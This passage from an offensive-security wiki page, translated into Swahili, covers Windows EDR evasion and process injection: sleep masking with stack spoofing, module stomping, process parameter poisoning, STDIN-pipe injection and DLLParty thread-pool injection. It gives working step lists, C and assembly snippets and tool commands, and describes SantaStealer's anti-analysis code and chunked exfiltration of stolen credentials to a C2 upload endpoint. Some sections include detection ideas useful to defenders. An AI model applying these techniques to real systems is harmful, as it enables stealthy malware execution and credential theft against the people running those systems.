Ubadilishaji kamili wa `CONTEXT` unaonekana wazi na unaweza kuleta hitilafu kwenye mifumo ya CET Shadow Stack kwa sababu `Rip` iliyoghushiwa lazima bado ilingane na steki kivuli ya maunzi. Muundo salama zaidi wa kuficha wakati wa usingizi ni:<sup>[[30]](#references)</sup>

- Chagua nyuzi nyingine katika mchakato huohuo na usome mipaka ya steki ya `NT_TIB` / TEB yake (`StackBase`, `StackLimit`) kupitia `NtQueryInformationThread`.
- Hifadhi nakala ya TEB/TIB halisi ya nyuzi ya sasa.
- Nasa muktadha halisi wa usingizi kwa kutumia `GetThreadContext`.
- Nakili **tu** `Rip` halisi kwenye muktadha wa udanganyifu, huku hali ya `Rsp`/rundiko iliyodanganywa ikibaki kama ilivyo.
- Wakati wa kipindi cha usingizi, nakili `NT_TIB` ya uzi wa udanganyifu kwenye TEB ya sasa ili vifuatiliaji vya rundiko vifungue ndani ya masafa halali ya rundiko.
- Baada ya kusubiri kukamilika, rejesha TIB na muktadha wa uzi wa awali.

Hii hudumisha kielekezi cha maagizo kinacholingana na CET huku ikiipotosha vifuatiliaji vya rundiko vya EDR vinavyoamini metadata ya rundiko ya TEB ili kuthibitisha ufunguaji wa rundiko.

### <span class="translation-source-anchor" id="apc-based-alternative-kraken-mask"></span>Mbadala unaotumia APC: Kraken Mask

Ikiwa uelekezaji wa foleni ya vipima muda una alama nyingi mno za utambuzi, mfuatano huo huo wa kulala, kusimba kwa njia fiche, kudanganya na kurejesha unaweza kutekelezwa kutoka kwenye uzi saidizi uliosimamishwa kwa kutumia APC zilizowekwa kwenye foleni:<sup>[[27]](#references)</sup>

- Unda uzi saidizi wenye `NtTestAlert` kama sehemu ya kuanzia.
- Weka fremu za `CONTEXT`/APC zilizoandaliwa kwenye foleni kwa `NtQueueApcThread`, kisha zimalize kwa `NtAlertResumeThread`.
- Hifadhi hali ya mnyororo kwenye lundo badala ya rundiko la uzi saidizi ili kuepuka kuishiwa na rundiko chaguomsingi la uzi la KB 64.
- Tumia `NtSignalAndWaitForSingleObject` kuashiria tukio la kuanza na kusubiri kwa kuzuia kwa wakati mmoja.
- Simamisha uzi mkuu kabla ya kurejesha TIB/muktadha (`NtSuspendThread` → rejesha → `NtResumeThread`) ili kupunguza muda wa hali ya mbio ambapo kichanganuzi kinaweza kunasa rundiko lililorejeshwa nusu.

Hii hubadilisha alama za `CreateTimerQueueTimer` + `NtContinue` na alama za uzi saidizi/APC huku ikidumisha malengo yale yale ya kufunika kwa RC4 na kudanganya rundiko.

Mawazo ya ziada ya utambuzi
- `NtSetInformationVirtualMemory` pamoja na `VmCfgCallTargetInformation` muda mfupi kabla ya kulala, kusubiri au kuelekeza APC.
- `GetThreadContext`/`SetThreadContext` zinazowekwa kabla na baada ya `WaitForSingleObject(Ex)`, `NtWaitForSingleObject`, `NtSignalAndWaitForSingleObject` au `ConnectNamedPipe`.
- `NtQueryInformationThread` ikifuatiwa na uandishi wa moja kwa moja kwenye mipaka ya rundiko ya TEB/TIB ya uzi wa sasa.
- Minyororo ya `NtQueueApcThread`/`NtAlertResumeThread` inayofikia kwa njia isiyo ya moja kwa moja `SystemFunction032`, `VirtualProtect` au visaidizi vya kurejesha ruhusa za sehemu.
- Matumizi ya mara kwa mara ya alama fupi za gadget kama vile `FF 23` (`jmp [rbx]`) au `FF E7` (`jmp rdi`) kama viini vya kuelekeza ndani ya moduli zilizotiwa sahihi.


## <span class="translation-source-anchor" id="precision-module-stomping"></span>Kukanyaga Moduli kwa Usahihi

Kukanyaga moduli hutekeleza mizigo kutoka sehemu ya **`.text` ya DLL ambayo tayari imepakiwa ndani ya mchakato lengwa** badala ya kutenga kumbukumbu ya faragha inayotekelezeka na inayoonekana wazi au kupakia DLL mpya ya kutolewa mhanga. Lengo la kubatilisha linapaswa kuwa **taswira iliyopakiwa na inayoungwa mkono na diski** ambayo nafasi yake ya msimbo inaweza kuchukua mzigo bila kuharibu njia za msimbo ambazo mchakato bado unahitaji.<sup>[[1]](#references)[[2]](#references)</sup>

### <span class="translation-source-anchor" id="reliable-target-selection"></span>Kuchagua lengo kwa kutegemewa

Kukanyaga kwa njia ya kijuujuu dhidi ya moduli za kawaida kama vile `uxtheme.dll` au `comctl32.dll` si jambo la kutegemewa: huenda DLL haijapakiwa katika mchakato wa mbali, na eneo la msimbo lililo dogo mno litaangusha mchakato. Mtiririko wa kazi unaotegemeka zaidi ni:

1. Orodhesha moduli za mchakato lengwa na uhifadhi **orodha ya kujumuisha ya majina pekee** ya DLL ambazo tayari zimepakiwa.
2. Unda payload kwanza na urekodi **ukubwa wake kamili kwa baiti**.
3. Changanua DLL zinazoweza kutumika zilizo kwenye diski na ulinganishe **`.text` `Misc_VirtualSize`** ya sehemu ya PE na ukubwa wa payload. Hili ni muhimu zaidi kuliko ukubwa wa faili kwa sababu linaonyesha ukubwa wa sehemu inayoweza kutekelezwa **inapopangiwa nafasi kwenye kumbukumbu**.
4. Changanua **Jedwali la Anwani za Uhamishaji (EAT)** na uchague RVA ya chaguo za kukokotoa zilizosafirishwa nje kama nafasi ya kuanzia ya stomp.
5. Kokotoa **wigo wa uharibifu**: ikiwa payload itazidi mpaka wa chaguo za kukokotoa zilizochaguliwa, itafuta exports zilizo karibu ambazo zimepangwa baada yake kwenye kumbukumbu.

Visaidizi vya kawaida vya upelelezi/uteuzi vinavyoonekana katika matumizi halisi:

```cmd
list-process-dlls.exe -p <PID> -n -o c:\payloads\modules.txt
python find-stompable-dlls.py -d c:\Windows\System32 -i c:\payloads\modules.txt <payload_size>
python dump-exports.py -f <dll_path>
python blast-radius.py -f <dll_path> -fnc <export_name> -s <payload_size>
```

Vidokezo vya utendaji
- Pendelea DLL **ambazo tayari zimepakiwa** katika mchakato wa mbali ili kuepuka telemetry ya `LoadLibrary`/upakiaji wa picha usiotarajiwa.
- Pendelea exports ambazo programu lengwa huzitekeleza mara chache; la sivyo, njia za kawaida za msimbo zinaweza kufikia baiti zilizobadilishwa kabla au baada ya kuundwa kwa uzi.
- Implanti kubwa mara nyingi huhitaji kubadilisha jinsi shellcode inavyopachikwa kutoka kwenye literal ya mfuatano hadi kwenye **kianzilishi cha safu ya baiti/chenye mabano ya kujikunja** ili bafa nzima iwakilishwe ipasavyo kwenye msimbo chanzo wa injector.

Mawazo ya ugunduzi
- Uandishi wa mbali katika **kurasa za utekelezaji zinazoungwa mkono na picha** (`MEM_IMAGE`, `PAGE_EXECUTE*`) badala ya ugawaji wa kawaida zaidi wa kumbukumbu binafsi za RWX/RX.
- Sehemu za kuingilia za exports ambazo baiti zake zilizo kwenye kumbukumbu hazilingani tena na faili husika iliyo kwenye diski.
- Uzi wa mbali au mabadiliko ya muktadha wa utekelezaji yanayoanza ndani ya export halali ya DLL ambayo baiti zake za mwanzo zimebadilishwa hivi majuzi.
- Mifuatano ya kutiliwa shaka ya `VirtualProtect(Ex)` / `WriteProcessMemory` inayolenga kurasa za `.text` za DLL, ikifuatiwa na uundaji wa uzi.

## <span class="translation-source-anchor" id="process-parameter-poisoning-p3"></span>Uchafuzi wa Vigezo vya Mchakato (P3)

Uchafuzi wa Vigezo vya Mchakato (P3) ni mbinu ya **kuingiza msimbo kwenye mchakato / kukwepa EDR** ambayo huepuka njia ya kawaida ya uandishi wa mbali (`VirtualAllocEx` + `WriteProcessMemory`). Badala ya kunakili baiti kwenye lengwa ambalo tayari linaendeshwa, hutumia ukweli kwamba Windows **hunakili vigezo teule vya uanzishaji vya `CreateProcessW` hadi kwenye mchakato mtoto** na kuvihifadhi ndani ya `PEB->ProcessParameters` (`RTL_USER_PROCESS_PARAMETERS`).<sup>[[28]](#references)[[29]](#references)</sup>

### <span class="translation-source-anchor" id="poisonable-carriers-copied-by-createprocessw"></span>Vibebaji vinavyoweza kuchafuliwa na kunakiliwa na `CreateProcessW`

Vibebaji muhimu ni:

- `lpCommandLine` → `RTL_USER_PROCESS_PARAMETERS.CommandLine`
- `lpEnvironment` (pamoja na `CREATE_UNICODE_ENVIRONMENT`) → `RTL_USER_PROCESS_PARAMETERS.Environment`
- `STARTUPINFO.lpReserved` → `RTL_USER_PROCESS_PARAMETERS.ShellInfo`

Masharti ya vitendo kwa vibebaji:

- `lpCommandLine` lazima ielekeze kwenye **kumbukumbu inayoweza kuandikwa** kwa ajili ya `CreateProcessW`, na ina kikomo cha **herufi 32,767 za Unicode** , ikijumuisha kikomeshi null.
- `lpEnvironment` lazima iwe kizuizi cha mazingira cha Unicode chenye mifuatano mfululizo ya `NAME=VALUE\0` inayoishia kwa `\0` ya ziada.
- `lpReserved` imehifadhiwa rasmi, kwa hiyo ulinganifu wa `ShellInfo` unapaswa kuchukuliwa kuwa maelezo ya utekelezaji badala ya mkataba thabiti uliorekodiwa.

Hii hugeuza uundaji wa kawaida wa mchakato kuwa **utaratibu wa kuhamisha mzigo**. Mwendeshaji huunda mchakato mtoto kwa data ya uanzishaji inayodhibitiwa na mshambuliaji na kuiacha Windows ifanye nakala kati ya michakato.

### <span class="translation-source-anchor" id="remote-lookup-flow-without-remote-write-apis"></span>Mtiririko wa utafutaji wa mbali bila API za uandishi wa mbali

Baada ya mchakato mtoto kuundwa, tafuta bafa iliyonakiliwa kwa kutumia mifumo ya **kusoma tu** :

1. `NtQueryInformationProcess(ProcessBasicInformation)` → pata `PROCESS_BASIC_INFORMATION.PebBaseAddress`
2. Soma `PEB` ya mbali
3. Fuatilia `PEB.ProcessParameters`
4. Soma `RTL_USER_PROCESS_PARAMETERS`
5. Tumia kielekezi kilichochaguliwa:
   - `parameters.CommandLine.Buffer`
   - `parameters.Environment`
   - `parameters.ShellInfo.Buffer`

Mtiririko wa chini kabisa:

```c
NtQueryInformationProcess(hProcess, ProcessBasicInformation, &pbi, sizeof(pbi), &retLen);
NtReadVirtualMemoryEx(hProcess, pbi.PebBaseAddress, &peb, sizeof(peb), &bytesRead, 0);
NtReadVirtualMemoryEx(hProcess, peb.ProcessParameters, &params, sizeof(params), &bytesRead, 0);
// params.CommandLine.Buffer / params.Environment / params.ShellInfo.Buffer
```

### <span class="translation-source-anchor" id="executing-the-copied-parameter-buffer"></span>Kutekeleza bafa ya vigezo iliyonakiliwa

Eneo la vigezo lililonakiliwa kwa kawaida ni `RW`, si la kutekelezeka. Mfuatano wa kawaida wa P3 ni:

1. Unda mchakato kama kawaida (bila kuusimamisha)
2. Fanya ukurasa wa kigezo uliochaguliwa uweze kutekelezeka kwa `NtProtectVirtualMemory` / `VirtualProtectEx`
3. Tumia tena kishikio cha uzi mkuu ambacho tayari kimerudishwa katika `PROCESS_INFORMATION`
4. Elekeza upya utekelezaji kwa `NtSetContextThread` (`CONTEXT_CONTROL`, andika juu ya `RIP`)

Tofauti na taratibu za kawaida za kuteka nyara uzi, hili **halihitaji** `SuspendThread` / `ResumeThread`; muktadha unaweza kubadilishwa moja kwa moja kupitia kishikio cha uzi mkuu kilichorudishwa.

Hii huepuka API kadhaa ambazo kwa kawaida hufuatiliwa kwa ajili ya udungaji:

- `VirtualAllocEx` / `NtAllocateVirtualMemory(Ex)`
- `WriteProcessMemory` / `NtWriteVirtualMemory`
- `CreateRemoteThread` / `NtCreateThreadEx`
- mara nyingi pia `SuspendThread` / `ResumeThread`

### <span class="translation-source-anchor" id="null-byte-limitation-and-staged-shellcode"></span>Kikomo cha baiti nul na shellcode ya hatua kwa hatua

Njia zote tatu za kubeba data ni **data ya mfuatano au inayofanana na mfuatano**, kwa hiyo mzigo ghafi wenye `0x00` hukatwa wakati wa uhamishaji. Suluhisho la vitendo ni **hatua ya kwanza isiyo na baiti nul** inayounda upya viambajengo wakati wa utekelezaji kisha kupakia hatua ya pili yoyote.

Muundo rahisi ni usanisi wa viambajengo kwa msingi wa XOR:

```asm
mov rax, XOR_A
mov r15, XOR_B
xor rax, r15 ; result = desired value, without embedding 0x00 bytes
```

Hii huruhusu hatua ya kwanza kuunda mifuatano kwenye stack, hoja za API, njia za DLL au kipakiaji cha shellcode cha hatua ya pili bila kuweka baiti nul ndani ya kigezo kinachosafirishwa.

### <span class="translation-source-anchor" id="stack-based-api-calls-from-the-first-stage"></span>Miito ya API inayotumia stack kutoka hatua ya kwanza

Wakati hatua ya kwanza lazima iite API kama vile `LoadLibraryA`, inaweza:

- kusukuma mfuatano/bafa kwenye steki ya mchakato lengwa
- kuhifadhi **nafasi ya shadow ya baiti 32 ya x64**
- kuweka `RCX`, `RDX`, `R8`, `R9` kuwa thamani zisizobadilika au viashiria vinavyohusiana na `RSP`
- kuweka `RSP` **ikiwa imepangiliwa kwa baiti 16** kabla ya mwito

Hatua ya pili inaweza kisha kunakiliwa kutoka kwenye steki hadi kwenye mgao wa `PAGE_READWRITE`, kubadilishwa kuwa `PAGE_EXECUTE_READ` kwa kutumia `VirtualProtect`, na kurukia huko, hivyo kuepuka mgao wa moja kwa moja wa RWX.

### <span class="translation-source-anchor" id="detection-ideas"></span>Mawazo ya ugunduzi

Fursa nzuri za kutafuta zilizotajwa na waandishi:

- `VirtualProtectEx` / `NtProtectVirtualMemory` kubadilisha **kurasa za vigezo vya mchakato ziweze kutekelezwa**
- mabadiliko hayo ya ulinzi yakifuatiwa na `SetThreadContext` / `NtSetContextThread`
- usomaji wa mbali wa `PEB` na kisha `RTL_USER_PROCESS_PARAMETERS`
- thamani ndefu au zenye entropy ya juu isivyo kawaida za `lpCommandLine`, `lpEnvironment`, au `STARTUPINFO.lpReserved` wakati wa kuunda mchakato

### <span class="translation-source-anchor" id="notes"></span>Vidokezo

- P3 ni **mbinu ya kuhamisha data kati ya michakato**, si primitive kamili ya utekelezaji yenyewe: kigezo kilichonakiliwa bado kinahitaji mabadiliko ya ruhusa ya utekelezaji na mbinu ya kuelekeza utekelezaji.
- Waandishi walizingatia `RtlCreateProcessReflection` / Dirty Vanity lakini wakaikataa kwa sababu ndani yake hutumia primitive zinazotia shaka kama vile `NtWriteVirtualMemory` na `NtCreateThreadEx`.

Kwa uwasilishaji wa payload kwenye mchakato wa Windows **uliopo** kupitia maelezo ya nyuzi, ukifuatiwa na utekaji wa anwani ya kurudi ya nyuzi inayosubiri, tazama [Kuita kwa Jina la Nyuzi na Utekaji wa Nyuzi Inayosubiri](windows-process-injection-thread-name-calling-waiting-thread-hijacking.md).

## <span class="translation-source-anchor" id="console-stdin-pipe-injection"></span>Uingizaji kupitia bomba la STDIN la koni

Mchakato tanzu wa koni shirikishi pia unaweza kutumiwa kama **primitive ya kuhamisha payload**. Kichochezi huelekeza ingizo sanifu la mchakato tanzu kwenye bomba na kutuma alama ikifuatiwa na shellcode. Baada ya programu ya koni kusoma data kwenye kumbukumbu yake binafsi, kichochezi hutafuta bafa hiyo, huifanya iweze kutekelezwa na kuelekeza uzi wa mchakato tanzu humo. Hii huepuka `VirtualAllocEx` na `WriteProcessMemory`, lakini bado ni uingizaji wa mchakato badala ya njia ya jumla ya kukwepa EDR.<sup>[[41]](#references)</sup>

Licha ya maelezo ya "bomba lenye jina", utekelezaji wa marejeo huita `CreatePipe`, ambayo huunda **bomba lisilo na jina**. Windows hutekeleza mabomba yasiyo na jina kwa kutumia vitu vya bomba vyenye majina ya kipekee ndani ya mfumo, lakini PoC haichagui njia ya `\\.\pipe\<name>` wala haiiti `CreateNamedPipe`. Huunda vishikio vinavyoweza kurithiwa kwa kutumia kifafanuzi chaguomsingi cha usalama, huweka kishikio cha kusoma kwenye `STARTUPINFO.hStdInput`, huweka `STARTF_USESTDHANDLES`, na kuwasha mchakato tanzu mpya huku urithishaji wa vishikio ukiwashwa. Kwa hiyo, PoC hii huzindua faili ya programu ya console iliyotolewa; haiunganishi bomba lake na mchakato uliopo.<sup>[[41]](#references)[[42]](#references)[[43]](#references)</sup>

### <span class="translation-source-anchor" id="reference-workflow"></span>Mtiririko wa marejeo

Utekelezaji hutumia mfuatano ufuatao:<sup>[[41]](#references)</sup>

1. Unda jozi za mabomba yasiyo na majina kwa ajili ya `STDIN` na `STDOUT` za mtoto. Ondoa urithi kwenye vishikio viwili vya upande wa mzazi na ufunge nakala za upande wa mtoto kwenye mzazi baada ya kuunda mchakato.
2. Zindua faili ya programu shirikishi kama vile `netsh.exe` au `nslookup.exe` ukitumia `CREATE_NEW_CONSOLE`. Mtoto hurithi vishikio vya kawaida vilivyoelekezwa upya.
3. Tuma safu kamili ya data ya mfumo wa jozi ya `rawData` kwa kutumia `WriteFile` kupitia kishikio cha `STDIN` cha upande wa mzazi. Programu ya console hutumia baiti hizo na kuacha nakala katika mojawapo ya maeneo yake ya faragha yaliyotengewa kumbukumbu.
4. Pitia nafasi ya anwani ya mtoto kwa kutumia `VirtualQueryEx`, soma maeneo yanayowezekana ya `MEM_PRIVATE` kwa kutumia `ReadProcessMemory`, na utafute alama mwanzoni mwa `rawData`.
5. Badilisha bafa iliyogunduliwa iwe `PAGE_EXECUTE_READWRITE` kwa kutumia `VirtualProtectEx`.
6. Tambua uzi mkuu, uusimamishe, weka `RIP` kuwa `found_address + 0x19` kwa kutumia `NtSetContextThread`, kisha uendelee nao.

```powershell
InjectSetConsole.exe C:\Windows\System32\netsh.exe
```

Utekelezaji uliotolewa ni mahususi kwa x64: hurekebisha `CONTEXT.Rip`, na mzigo wake uliopachikwa ni msimbo wa ganda wa x64. `rawData` huanza na alama ya baiti 25, kwa hiyo baiti zinazotekelezeka huanza kwenye nafasi ya heksadesimali `0x19`. Unapobadilisha mzigo, hifadhi mpangilio huo au usasishe alama, vekta ya utafutaji, ukubwa wa safu na nafasi ya utekelezaji kwa pamoja. Maoni katika msimbo wa chanzo pia yanaorodhesha `0x0A`, `0x0D` na `0x1A` kuwa vibambo visivyokubalika. Mtiririko huu haubadilishi tokeni au haki za mtoto.<sup>[[41]](#references)</sup>

Kwa mifano ya wasaidizi wadogo asilia na mifumo ya uundaji wa mizigo, tazama [Mizigo ya Windows C](windows-local-privilege-escalation/windows-c-payloads.md).

## <span class="translation-source-anchor" id="thread-pool-callback-dll-injection-without-shellcode-dllparty"></span>Uingizaji wa DLL kupitia callback ya thread pool bila msimbo wa ganda (DLLParty)

DLLParty hurekebisha uingizaji wa thread pool wa mtindo wa PoolParty ili kusababisha worker wa lengo lililopo kuita `LoadLibraryA`, badala ya kutekeleza stub ya callback iliyoingizwa. Primitive yake ya dispatch ni ukamilishaji wa `TP_DIRECT` unaowekwa kwenye foleni ya mlango wa ukamilishaji wa I/O wa pool ya lengo. Hii haikwepi ruhusa za mchakato: PoC huita `OpenProcess(PROCESS_ALL_ACCESS)` na inahitaji kumbukumbu ya lengo iweze kusomwa/kuandikwa, pamoja na vishikio vya worker-factory na mlango wa ukamilishaji vinavyoweza kunakiliwa.<sup>[[46]](#references)[[47]](#references)</sup>

Kwenye Windows x64, worker hupitisha kielekezi cha `TP_CALLBACK_INSTANCE` kilichohifadhiwa kwenye stack yake kupitia `RCX`, hoja ya kwanza ya callback. `LoadLibraryA` hutafsiri kielekezi hicho hicho kama `LPCSTR`. Katika njia iliyojaribiwa, `TppWorkerThread` huunda kielekezi kwenye `RSP+0x178`, huku uandishi wake wa kwanza wa kawaida ndani ya kitu hicho ukiwa kwenye `RSP+0x1d0`. Kwa hiyo, njia ya DLL iliyokamilishwa kwa null na inayotoshea ndani ya kiambishi awali hiki cha baiti 0x58 inaweza kuwekwa mwanzoni mwa instance bila kufutwa kabla ya dispatch. Huu ni uchunguzi mahususi kwa build, si dhamana ya ABI ya Windows iliyoandikwa.<sup>[[46]](#references)[[47]](#references)</sup>

Mtiririko wa marejeo ni:<sup>[[46]](#references)[[47]](#references)</sup>

1. Orodhesha vishikio vya lengo kwa kutumia `NtQuerySystemInformation(SystemHandleInformation)` na utambue `TpWorkerFactory` kwa kuuliza aina za objekti. Nakili kishikio cha worker-factory na uulize `WorkerFactoryBasicInformation`; `StartParameter` hutoa `TP_POOL` ya mbali. Ruka factory zenye `TotalWorkerCount == 0`.
2. Soma `TP_POOL.CompletionPort` na utembee orodha ya faragha ya wafanyakazi wa pool. Kwenye build ya Windows 10 19045 x64 iliyojaribiwa (`ntdll.dll 10.0.19041.4842`), kichwa chake kiko `pool+0x60`; kila kiungo kiko `worker+0x10`, kwa hiyo nafasi ya callback-instance katika `worker+0x38` ni sawa na `link+0x28`. PoC hukagua mpangilio wa pointer, ulinganifu wa viungo, umiliki wa pool, ID za nyuzi zisizo sifuri, nodi zilizojirudia, na kichwa thabiti cha orodha.
3. Andika njia ya DLL katika nafasi ya **kila** mfanyakazi aliyerejeshwa, kwa sababu ukamilishaji uliowekwa kwenye foleni unaweza kushughulikiwa na mfanyakazi yeyote. Weka `TP_DIRECT` yenye `Callback = LoadLibraryA` katika kumbukumbu inayoweza kuandikwa ya mchakato lengwa. PoC hutumia `last_slot-0x500` kwenye stack ya mfanyakazi badala ya `VirtualAllocEx`; nafasi hiyo imebainishwa kwa majaribio na haipaswi kugongana na data amilifu ya stack.
4. Nakili handle ya completion-port ya mchakato lengwa na uite `ZwSetIoCompletion(port, remote_direct, 0, 0, 0)`. Anwani ya `TP_DIRECT` ya mbali ndiyo ufunguo wa completion. Kisha mfanyakazi aliyepo huita `LoadLibraryA` kwa kutumia pointer yake ya callback-instance iliyoandikwa upya, na kupakia DLL ambayo tayari inaweza kufikiwa na mchakato lengwa.

PoC hupokea PID ya mchakato lengwa (`DLLParty.exe <target_pid>`) na hutumia njia ya DLL iliyowekwa moja kwa moja kwenye `DLLParty.cpp`; weka njia inayoweza kufikiwa na mchakato lengwa kabla ya kujenga executable ya x64. Pia hutumia anwani ya `LoadLibraryA` ya mchakato wake kama callback ya mbali, kwa hiyo hukisia kwamba anwani hiyo ni halali katika mchakato lengwa. Msimbo hauhakiki urefu wa njia dhidi ya kiambishi awali cha baiti 0x58, wala kama upitiaji wa wafanyakazi ulipata nafasi kabla ya kuorodhesha kipengele cha mwisho. Thibitisha upya offset za faragha, mpangilio wa stack, na nafasi inayoweza kuandikwa kwa build ya mchakato lengwa. Kuacha kutumia `CreateRemoteThreadEx`, shellcode, na `VirtualAllocEx` hakuondoi uandishi kati ya michakato wala telemetry ya upakiaji wa DLL.<sup>[[46]](#references)[[47]](#references)</sup>

## <span class="translation-source-anchor" id="santastealer-tradecraft-for-fileless-evasion-and-credential-theft"></span>Mbinu za SantaStealer za Kukwepa Ugunduzi Bila Faili na Kuiba Sifa za Kuingia

SantaStealer (pia hujulikana kama BluelineStealer) inaonyesha jinsi wizi wa taarifa wa kisasa unavyochanganya ukwepaji wa AV, hatua za kuzuia uchanganuzi na ufikiaji wa sifa za kuingia katika mtiririko mmoja wa kazi.<sup>[[24]](#references)</sup>

### <span class="translation-source-anchor" id="keyboard-layout-gating--sandbox-delay"></span>Udhibiti kwa mpangilio wa kibodi na kuchelewesha sandbox

- Bendera ya usanidi (`anti_cis`) huorodhesha mipangilio ya kibodi iliyosakinishwa kupitia `GetKeyboardLayoutList`. Ikiwa mpangilio wa Kisiriliki utapatikana, sampuli huacha alama tupu ya `CIS` na kusitisha utekelezaji kabla ya kuendesha wezi, kuhakikisha kwamba haiwahi kuwashwa katika maeneo yaliyotengwa huku iki留下a alama ya kutafutwa.

```c
HKL layouts[64];
int count = GetKeyboardLayoutList(64, layouts);
for (int i = 0; i < count; i++) {
    LANGID lang = PRIMARYLANGID(HIWORD((ULONG_PTR)layouts[i]));
    if (lang == LANG_RUSSIAN) {
        CreateFileA("CIS", GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, 0, NULL);
        ExitProcess(0);
    }
}
Sleep(exec_delay_seconds * 1000); // config-controlled delay to outlive sandboxes
```

### <span class="translation-source-anchor" id="layered-check_antivm-logic"></span>Mantiki ya `check_antivm` yenye tabaka nyingi

- Toleo A hupitia orodha ya michakato, hukokotoa heshi ya kila jina kwa checksum maalum ya mzunguko, kisha huilinganisha na orodha zilizopachikwa za vizuizi vya vitatuzi/sandbox; hurudia checksum hiyo kwa jina la kompyuta na hukagua saraka za kazi kama vile `C:\analysis`.
- Toleo B hukagua sifa za mfumo (idadi ya chini ya michakato, muda wa hivi karibuni tangu kuwashwa), huita `OpenServiceA("VBoxGuest")` ili kugundua nyongeza za VirtualBox, na hukagua muda wakati wa kusubiri ili kutambua hatua moja moja za utatuzi. Ugunduzi wowote husababisha kusitisha kabla moduli hazijazinduliwa.

### <span class="translation-source-anchor" id="fileless-helper--double-chacha20-reflective-loading"></span>Kisaidizi kisicho na faili + upakiaji wa kutafakari wa ChaCha20 mara mbili

- DLL/EXE kuu hupachika kisaidizi cha kitambulisho cha Chromium ambacho ama huachwa kwenye diski au kupangwa mwenyewe kwenye kumbukumbu; hali isiyo na faili hutatua imports/relocations yenyewe ili kuepuka kuandika faili saidizi.
- Kisaidizi hicho huhifadhi DLL ya hatua ya pili iliyosimbwa kwa njia fiche mara mbili kwa ChaCha20 (funguo mbili za baiti 32 + nonce za baiti 12). Baada ya mizunguko yote miwili, hupakia blob kwa kutafakari (bila `LoadLibrary`) na kuita exports `ChromeElevator_Initialize/ProcessAllBrowsers/Cleanup` zilizotokana na [ChromElevator](https://github.com/xaitax/Chrome-App-Bound-Encryption-Decryption).<sup>[[25]](#references)</sup>
- Taratibu za ChromElevator hutumia uingizaji wa moja kwa moja wa syscall kwa njia ya reflective process hollowing ili kujipenyeza kwenye kivinjari cha Chromium kinachoendelea, kurithi funguo za AppBound Encryption, na kusimbua nywila/cookies/kadi za mkopo moja kwa moja kutoka kwenye hifadhidata za SQLite licha ya uimarishaji wa ABE.


### <span class="translation-source-anchor" id="modular-in-memory-collection--chunked-http-exfil"></span>Mkusanyiko wa moduli kwenye kumbukumbu na uchujaji wa data wa HTTP kwa mafungu

- `create_memory_based_log` hukagua jedwali la kimataifa la viashiria vya utendaji vya `memory_generators` na kuanzisha thread moja kwa kila moduli iliyowashwa (Telegram, Discord, Steam, picha za skrini, hati, viendelezi vya kivinjari, n.k.). Kila thread huandika matokeo kwenye bafa zinazoshirikiwa na kuripoti idadi ya faili baada ya kipindi cha kusubiri cha takriban sekunde 45 cha kujiunga.
- Baada ya kukamilika, kila kitu hubanwa kuwa ZIP kwa kutumia maktaba ya `miniz` iliyounganishwa tuli, kama `%TEMP%\\Log.zip`. Kisha `ThreadPayload1` husubiri sekunde 15 na kutuma kumbukumbu hiyo kwa mafungu ya MB 10 kupitia HTTP POST kwenda `http://<C2>:6767/upload`, ikiiga mpaka wa kivinjari wa `multipart/form-data` (`----WebKitFormBoundary***`). Kila fungu huongeza `User-Agent: upload`, `auth: <build_id>`, `w: <campaign_tag>` ya hiari, na fungu la mwisho huongeza `complete: true` ili C2 ijue kuwa uunganishaji upya umekamilika.

## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [Mbinu za Kina za Kukwepa Ulinzi: Kukanyaga Moduli kwa Usahihi](https://medium.com/@toneillcodes/advanced-evasion-tradecraft-precision-module-stomping-b51feb0978fe)
- [2] [toneillcodes/windows-process-injection](https://github.com/toneillcodes/windows-process-injection)
- [3] [Crystal Kit – blogu](https://rastamouse.me/crystal-kit/)
- [4] [rasta-mouse/Crystal-Kit](https://github.com/rasta-mouse/Crystal-Kit)
- [5] [Elastic – Fuatiliaji wa miito ya programu, hakuna tena mianya ya bure kwa programu hasidi](https://www.elastic.co/security-labs/call-stacks-no-more-free-passes-for-malware)
- [6] [Crystal Palace – nyaraka](https://tradecraftgarden.org/docs.html)
- [7] [simplehook – mfano](https://tradecraftgarden.org/simplehook.html)
- [8] [stackcutting – mfano](https://tradecraftgarden.org/stackcutting.html)
- [9] [Draugr – PIC ya kuiga mfuatano wa miito](https://github.com/NtDallas/Draugr)
- [10] [Unit42 – Msururu Mpya wa Maambukizi na Uficheaji Unaotegemea ConfuserEx wa DarkCloud Stealer](https://unit42.paloaltonetworks.com/new-darkcloud-stealer-infection-chain/)
- [11] [Synacktiv – Je, unapaswa kuamini kutokuamini kwako? Kukwepa ukaguzi wa hali ya Zscaler](https://www.synacktiv.com/en/publications/should-you-trust-your-zero-trust-bypassing-zscaler-posture-checks.html)
- [12] [Check Point Research – Kabla ya ToolShell: Kuchunguza Operesheni za Awali za Storm-2603 za Ransomware](https://research.checkpoint.com/2025/before-toolshell-exploring-storm-2603s-previous-ransomware-operations/)
- [13] [Hexacorn – DLL ForwardSideLoading: Matumizi Mabaya ya Eksporti Zilizopitishwa](https://www.hexacorn.com/blog/2025/08/19/dll-forwardsideloading/)
- [14] [Orodha ya Eksporti Zilizopitishwa za Windows 11 (apis_fwd.txt)](https://hexacorn.com/d/apis_fwd.txt)
- [15] [Microsoft Learn – Mpangilio wa utafutaji wa maktaba ya kiungo zinazobadilika](https://learn.microsoft.com/en-us/windows/win32/dlls/dynamic-link-library-search-order)
- [16] [Microsoft Learn – Usalama wa mchakato na haki za ufikiaji](https://learn.microsoft.com/en-us/windows/win32/procthread/process-security-and-access-rights)
- [17] [Microsoft – Rejeleo la EKU (MS-PPSEC)](https://learn.microsoft.com/openspecs/windows_protocols/ms-ppsec/651a90f3-e1f5-4087-8503-40d804429a88)
- [18] [Sysinternals – Kichunguzi cha Michakato](https://learn.microsoft.com/sysinternals/downloads/procmon)
- [19] [Kizindua cha CreateProcessAsPPL](https://github.com/2x7EQ13/CreateProcessAsPPL)
- [20] [Zero Salarium – Kukabiliana na EDR kwa Usaidizi wa Protected Process Light (PPL)](https://www.zerosalarium.com/2025/08/countering-edrs-with-backing-of-ppl-protection.html)
- [21] [Zero Salarium – Vunja Ganda la Kinga la Windows Defender kwa Mbinu ya Kuelekeza Upya Folda](https://www.zerosalarium.com/2025/09/Break-Protective-Shell-Windows-Defender-Folder-Redirect-Technique-Symlink.html)
- [22] [Microsoft – rejea ya amri ya mklink](https://learn.microsoft.com/windows-server/administration/windows-commands/mklink)
